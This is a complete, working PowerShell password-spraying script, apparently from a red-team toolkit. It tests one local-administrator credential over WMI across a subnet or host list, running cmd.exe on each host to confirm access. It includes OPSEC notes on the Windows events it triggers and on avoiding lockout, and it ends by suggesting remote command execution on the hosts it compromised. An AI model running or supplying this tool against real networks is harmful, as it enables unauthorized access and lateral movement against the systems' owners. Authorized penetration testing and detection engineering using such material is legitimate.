#Requires -Version 5.1
# ATT&CK: T1110.003 - Brute Force: Password Spraying
# OPSEC: Triggers 4104 (ScriptBlock logging), 4648 (explicit credential logon, one per host),
#        4624/4625 on each target (logon success/failure), Sysmon 20 (WMI activity) on targets,
#        5156 (network connection) per host probed. Local accounts have no domain lockout
#        policy but may have local lockout — each host is tested once only by design.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][string]$User,
    [Parameter(Mandatory)][string]$Password,
    [string]$HostFile  = "",
    [string]$Subnet    = "",
    [int]$Threads      = 20,
    [int]$TimeoutMs    = 3000,
    [string]$OutFile   = "",
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    Local admin credential spray via WMI. No external tools required.

.DESCRIPTION
    Tests a single credential against multiple hosts using Win32_Process.Create() over WMI.
    A successful process creation (return value 0) confirms local admin access.
    Uses RunspacePool for parallel probing — same pattern as tcp_scan.ps1.
    Port 135 (RPC endpoint mapper) is pre-checked before WMI to skip dead hosts.

    Local accounts avoid domain lockout policies, making spray safe at moderate concurrency.
    Each host is tested exactly once — no lockout risk from this script alone.

.PARAMETER User
    Local account username (e.g. 'administrator' or '.\localadmin').

.PARAMETER Password
    Plaintext password to test.

.PARAMETER HostFile
    Path to a file with one hostname or IP per line.

.PARAMETER Subnet
    CIDR notation subnet to spray (e.g. 192.168.1.0/24). Expanded to individual IPs.

.PARAMETER Threads
    Concurrent WMI attempts. Default: 20.

.PARAMETER TimeoutMs
    Per-host timeout in milliseconds. Default: 3000.

.PARAMETER OutFile
    Append accessible hosts to this file.

.EXAMPLE
    # From a host list (output of ad_enum.ps1 -Module computers)
    .\local_admin_spray.ps1 -User administrator -Password "Summer2024!" -HostFile computers.txt

    # Subnet spray
    .\local_admin_spray.ps1 -User localadmin -Password "P@ssw0rd" -Subnet 192.168.1.0/24

    # Save results
    .\local_admin_spray.ps1 -User admin -Password "hash" -HostFile hosts.txt -OutFile access.txt
#>

if ($HostFile -eq "" -and $Subnet -eq "") {
    Write-Host "[-] Specify -HostFile or -Subnet." -ForegroundColor Red
    exit 1
}

# ── Subnet expansion (reused from tcp_scan.ps1 pattern) ───────────────────────
function Expand-CIDR {
    param([string]$CIDR)
    $parts  = $CIDR -split '/'
    $bytes  = [Net.IPAddress]::Parse($parts[0]).GetAddressBytes(); [Array]::Reverse($bytes)
    $base   = [BitConverter]::ToUInt32($bytes, 0)
    $prefix = [int]$parts[1]
    $mask   = if ($prefix -eq 0) { [uint32]0 } else { [uint32](0xFFFFFFFF -shl (32 - $prefix)) }
    $net    = $base -band $mask
    $bcast  = $net -bor (-bnot $mask -band 0xFFFFFFFF)
    $hosts  = @()
    for ([uint32]$i = $net + 1; $i -lt $bcast; $i++) {
        $b = [BitConverter]::GetBytes($i); [Array]::Reverse($b)
        $hosts += [Net.IPAddress]::new($b).ToString()
    }
    return $hosts
}

# ── Build target list ─────────────────────────────────────────────────────────
$targets = @()
if ($Subnet -ne "") {
    $targets = Expand-CIDR $Subnet
} else {
    $targets = @(Get-Content $HostFile)
}

Write-Host "[*] Local admin spray: $User / $('*' * $Password.Length)" -ForegroundColor Yellow
Write-Host "    Targets : $($targets.Count) hosts | Threads=$Threads | Timeout=${TimeoutMs}ms" -ForegroundColor White
Write-Host ""

# ── Credential object (built once, passed into runspaces) ─────────────────────
$secPwd = ConvertTo-SecureString $Password -AsPlainText -Force
$cred   = New-Object System.Management.Automation.PSCredential($User, $secPwd)

# ── Spray scriptblock ──────────────────────────────────────────────────────────
$sprayScript = {
    param([string]$h, [System.Management.Automation.PSCredential]$c, [int]$t)

    # Port 135 pre-check (RPC endpoint mapper required for WMI)
    $tcp = New-Object System.Net.Sockets.TcpClient
    try {
        $ar = $tcp.BeginConnect($h, 135, $null, $null)
        if (-not $ar.AsyncWaitHandle.WaitOne($t, $false)) { return $null }
        $tcp.EndConnect($ar)
    } catch { return $null }
    finally { try { $tcp.Close() } catch { } }

    # WMI process creation test
    try {
        $r = Invoke-WmiMethod -Class Win32_Process -Name Create `
            -ArgumentList "cmd.exe /c exit" `
            -ComputerName $h `
            -Credential $c `
            -ErrorAction Stop
        if ($r.ReturnValue -eq 0) {
            # Kill the test process we just spawned
            try {
                Stop-Process -Id $r.ProcessId -Force -ErrorAction SilentlyContinue
                Invoke-WmiMethod -Class Win32_Process -Name Terminate `
                    -Filter "ProcessId=$($r.ProcessId)" `
                    -ComputerName $h -Credential $c -ErrorAction SilentlyContinue | Out-Null
            } catch { }
            return $h
        }
    } catch { }
    return $null
}

# ── RunspacePool ───────────────────────────────────────────────────────────────
$pool = [RunspaceFactory]::CreateRunspacePool(1, $Threads)
$pool.Open()
$jobs = [System.Collections.Generic.List[hashtable]]::new()

foreach ($h in $targets) {
    $ps = [PowerShell]::Create()
    $ps.RunspacePool = $pool
    $ps.AddScript($sprayScript).AddArgument($h).AddArgument($cred).AddArgument($TimeoutMs) | Out-Null
    $jobs.Add(@{ PS = $ps; Handle = $ps.BeginInvoke(); Host = $h })
}

Write-Progress -Activity "Spraying $($targets.Count) hosts" -Status "Running..."

$accessible = @()
$done = 0
foreach ($job in $jobs) {
    $result = $job.PS.EndInvoke($job.Handle)
    $done++
    Write-Progress -Activity "Spraying $($targets.Count) hosts" `
                   -Status "$done/$($targets.Count)" `
                   -PercentComplete ([int]($done / $targets.Count * 100))

    if ($result) {
        $accessible += $result
        Write-Host "[+] ACCESSIBLE: $result" -ForegroundColor Green
        if ($OutFile -ne "") { $result | Out-File -FilePath $OutFile -Append -Encoding utf8 }
    }
    $job.PS.Dispose()
}

$pool.Close(); $pool.Dispose()
Write-Progress -Activity "Spraying $($targets.Count) hosts" -Completed

Write-Host ""
Write-Host "[*] $($accessible.Count) host(s) accessible as $User." -ForegroundColor Yellow

if ($accessible.Count -gt 0) {
    Write-Host "[*] Next: .\wmi_exec.ps1 -Target <host> -Command '...' -User $User -Password '...'" -ForegroundColor Yellow
}
Write-Host "[*] Done." -ForegroundColor Yellow
